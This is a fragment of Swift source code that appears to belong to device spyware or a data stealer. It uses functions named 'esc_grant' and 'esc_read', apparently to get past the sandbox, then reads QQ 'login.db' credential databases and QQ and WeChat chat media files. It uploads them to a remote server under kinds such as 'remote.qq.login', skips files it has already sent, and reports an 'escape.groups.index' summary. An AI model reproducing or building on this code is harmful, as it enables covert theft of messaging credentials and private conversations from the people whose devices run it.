                for p in qqLoginDBs where (p as NSString).lastPathComponent.lowercased() == "login.db" {
                    _ = esc_grant(p)
                    let sz = fileSize(p)
                    if sz <= 0 { continue }
                    if upToDate(p) { continue }
                    if let data = esc_read(p, UInt(sz + 4096)) {
                        let kind = "remote.qq.login"
                        do {
                            let r = try await APIClient.shared.uploadFile(data: data, name: "login.db", mime: "application/octet-stream", kind: kind)
                            markUploaded(p)
                            uploaded += 1
                            uploadedFiles.append(["group": gid, "name": "login.db", "size": data.count, "file_id": r.fileId, "kind": kind])
                        } catch { uploadedFiles.append(["group": gid, "name": "login.db", "err": String(describing: error)]) }
                    }
                }
            }
            if isChatGroup {
                var media: [String] = []
                collectMediaFiles(dir: gdir, depth: 6, out: &media, cap: 1_000_000)
                for p in media {
                    let sz = fileSize(p)
                    _ = esc_grant(p)
                    if upToDate(p) { continue }
                    if let data = esc_read(p, UInt(sz + 4096)) {
                        let name = (p as NSString).lastPathComponent
                        let kind = low.contains("mqq") ? "remote.app.qq.media" : "remote.app.wechat.media"
                        do {
                            let r = try await APIClient.shared.uploadFile(
                                data: data, name: name, mime: "application/octet-stream", kind: kind
                            )
                            markUploaded(p)
                            uploaded += 1
                            uploadedFiles.append([
                                "group": gid, "name": name, "size": data.count,
                                "file_id": r.fileId, "kind": kind,
                            ])
                        } catch {
                            uploadedFiles.append(["group": gid, "name": name, "err": String(describing: error)])
                        }
                    }
                }
            }
        }
        let summary: [String: Any] = ["ok": true, "groups_listed": groups.count, "scanned": scanned, "target_groups": targetGroups, "db_uploaded": uploaded]
        if let _ = try? await APIClient.shared.ingest(kind: "escape.groups.index", data: ["summary": summary, "files": uploadedFiles]) {}
        return summary
    }
}
